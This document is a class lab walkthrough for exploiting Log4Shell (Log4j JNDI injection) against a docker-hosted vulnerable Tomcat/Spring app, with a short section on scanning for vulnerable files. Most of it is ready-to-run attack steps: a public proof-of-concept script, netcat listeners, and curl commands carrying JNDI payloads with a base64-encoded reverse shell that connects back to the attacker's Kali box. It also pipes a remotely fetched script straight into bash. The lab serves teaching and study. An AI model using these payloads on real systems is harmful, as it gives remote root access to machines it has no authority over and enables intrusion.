# Exploiting Log4j Vulnerable Application
### Network
| Hostname  | Linux Distro | IP Address |
| ------------- | ------------- | ------------- | 
| Kali | Kali 2021.4  | 192.168.1.101  |
| Ubuntu  | Ubuntu 20.04.3 | 192.168.1.100  |

### Exploitable Host Setup
To configure an exploitable host, we are going to use a docker file to install a vulnerable web application for a tomcat server on the Ubuntu box.

Open an SSH connection to the Ubuntu workstation from the Kali box.

Clone the GitHub repository to the root home folder:
```
git clone https://github.com/kozmer/log4j-shell-poc
cd log4j-shell-poc
```

Remove the file `poc.py`. This is the exploit we will use on the Kali box and it is not necessary to be on this machine.
```
rm poc.py
rm requirements.txt
```

Install docker
```
sudo apt install docker.io
```

Build the docker file
```
sudo docker build -t log4j-shell-poc
```

Run the file
```
sudo docker run --network host log4j-shell-poc
```

### Exploiting the Vulnerable Application
Clone the GitHub repository to the Kali Box in the user home folder:
```
git clone https://github.com/kozmer/log4j-shell-poc
cd log4j-shell-poc
```

You will need to download the Java SE Development kit 8u20 from: https://www.oracle.com/java/technologies/javase/javase8-archive-downloads.html#license-lightbox. An oracle account is needed but it's free.

Place the downloaded file into the log4j-shell-poc directory and unpack it
```
sudo tar -xf jdk-8u20-linux-x64.tar.gz
```

Install pip and python3. We will need this to run the exploit
```
sudo apt install python3
sudo apt install pip
```

Install the requirements
```
pip install -r requirements.txt
```

All we need from this directory at this point is the poc.py and jdk file, so feel free to clean up a little.

Before we run the exploit, lets update the verbiage to be more clear!
I found [this modified version](https://github.com/kozmer/log4j-shell-poc/blob/99e7790c3ef7c8f106d7fb9a5a798688a942b36b/poc.py) of the poc.py file which has extra options for more versatility.

Start the exploit:
```
sudo python3 poc.py --serversip 192.168.101 --webport 8000 --ncip 192.168.1.101 --ncport 9001
```
* Note: "serversip" here referes to a python server that the exploit sets up on the Kali Box. This is not the IP of the tomcat server.

Start a netcat session from a new terminal 
```
nc -nvlp 9001
```

Open the webserver in a the browser
```
http://192.168.1.100:8080/
```

You may have noticed that after running the poc.py file, starting the python server, an injection command was printed. This is what we will use to exploit the box!

![The_Payload](https://user-images.githubusercontent.com/59936853/155239908-ab6a5a5e-e7ba-4291-b3f3-02c747473bc9.PNG)

Copy this command and put in the username box on the webapp:

![Username](https://user-images.githubusercontent.com/59936853/155239979-393a8b2f-d5db-458c-bed9-63a541fa3ef1.PNG)

Then hit the login button and watch the magic unfold:

![Explit_Working](https://user-images.githubusercontent.com/59936853/155240021-ef3db612-b00d-4540-97f6-748519a1e5b9.PNG)

In the netcat session you will have root privileges and the power to commit some tomfoolery.

### Scanning for the Vulnerability

In a new terminal, open a new ssh connection the Tomcat server.
Then download the log4j scanner:
```
sudo -i
apt install unzip locate
updatedb
wget https://raw.githubusercontent.com/rubo77/log4j_checker_beta/main/log4j_checker_beta.sh -q -O - | bash 
```

This scanner will print out all vulnerable log4j files and where to find them so that they can be updated!

![starting_the_scanner](https://user-images.githubusercontent.com/59936853/155242079-15966b55-8ab2-466d-9320-8bb754236b69.PNG)
![vulns_detected](https://user-images.githubusercontent.com/59936853/155242090-6021d2d1-4e90-4b85-90c5-0e81aca5a131.PNG)
![6_vulns](https://user-images.githubusercontent.com/59936853/155242098-7e6e1700-d846-458b-934b-cc4e595769da.PNG)


# Class Demo Exploitation
***
This was the demonstration we did in class, it is nothing more than a proof of concept
***
### Exploitation Steps

On your Kali machine, download the exploit file, unzip it, and run it
```
wget https://github.com/black9/Log4shell_JNDIExploit/raw/main/JNDIExploit.v1.2.zip
unzip JNDIExploit.v1.2.zip
java -jar JNDIExploit-1.2-SNAPSHOT.jar -i your-private-ip -p 8888
```

Your Bad LDAP server should now be running on your Kali machine like below

![](https://github.com/richnadeau/Secure-Web-Application-CTF-Nadeau-Notter/blob/main/Screenshots/Log4J/Bad-LDAP.JPG?raw=true)

You can now trigger the exploit by running this following command on Kali (the -H command puts in a custom header of your choosing):

`curl target-ip-address:8080 -H 'X-Api-Version: ${jndi:ldap://attacker-ip:1389/Basic/Command/Base64/bWtub2QgL3RtcC9iYWNrcGlwZSBw}'`

`curl target-ip-address:8080 -H 'X-Api-Version: ${jndi:ldap://attacker-ip:1389/Basic/Command/Base64/L2Jpbi9zaCAwPC90bXAvYmFja3BpcGUgfCBuYyAxOTIuMTY4LjEuMTAxIDQ0NDQgMT4vdG1wL2JhY2twaXBl}'`

You can put in any command you want after the "Base64" part of the URL. You just need to make sure it is encoded in Base64. Below is a good source for encoding malicious commands that you want to run on the target box.

https://www.base64encode.org/

**NOTE:** In the example shown above, I curled both `mknod /tmp/backpipe p` and `/bin/sh 0</tmp/backpipe | nc 192.168.1.101 4444 1>/tmp/backpipe` encoded in base64 to the target box (192.168.1.100) so that it would open a reverse shell on my Kali box (192.168.1.101). I opened up a listener on my Kali machine using `nc -nlvp 4444` before running the exploit so that I would connect to the target machine using netcat. There are many different ways you can gain access to the box as you can send any remote commands over to the target box that you want as long as they are encoded via Base64, this is just the way we did it!

Below is a screenshot of a successful exploitation of Log4J.

![](https://github.com/richnadeau/Secure-Web-Application-CTF-Nadeau-Notter/blob/main/Screenshots/Log4J/Working-Exploit.JPG?raw=true)

## Configuration with Example Vulnerable Webserver
### Install Docker
```
sudo apt install docker
sudo apt install docker-compose
```

### Install git
```
sudo apt install git
```

### Clone the repo for the log4j website sample
```
git clone https://github.com/christophetd/log4shell-vulnerable-app
```

### Setup the log4j website
```
cd log4shell-vulnerable-app
sudo docker run --name vulnerable-app --rm -p 8080:8080 ghcr.io/christophetd/log4shell-vulnerable-app
```

This is what it will look like after docker run is finished setting up the log4J vulnerable app on your server.

![](https://github.com/richnadeau/Secure-Web-Application-CTF-Nadeau-Notter/blob/main/Screenshots/Log4J/Spring.JPG?raw=true)

You should now be able to connect to this webpage from your kali box with this address `http://address_of_machine:8080/`

This will print an error message. That is because there is currently nothing running through it.

**NOTE:** This Below part before the exploitation steps is another way to set up the vulnerable box.

Build the docker file so that your target server can be vulnerable to Log4J:

```
docker build . -t vulnerable-app
docker run -p 8080:8080 --name vulnerable-app --rm vulnerable-app
```

## Worked Cited
https://github.com/kozmer/log4j-shell-poc/

https://github.com/christophetd/log4shell-vulnerable-app

https://shadowslayerqwerty.medium.com/creating-a-netcat-reverse-shell-without-e-89b45134de99 (Reverse Shell working with NC being weird)

https://www.makeuseof.com/a-step-by-step-guide-to-installing-apache-tomcat-linux/ 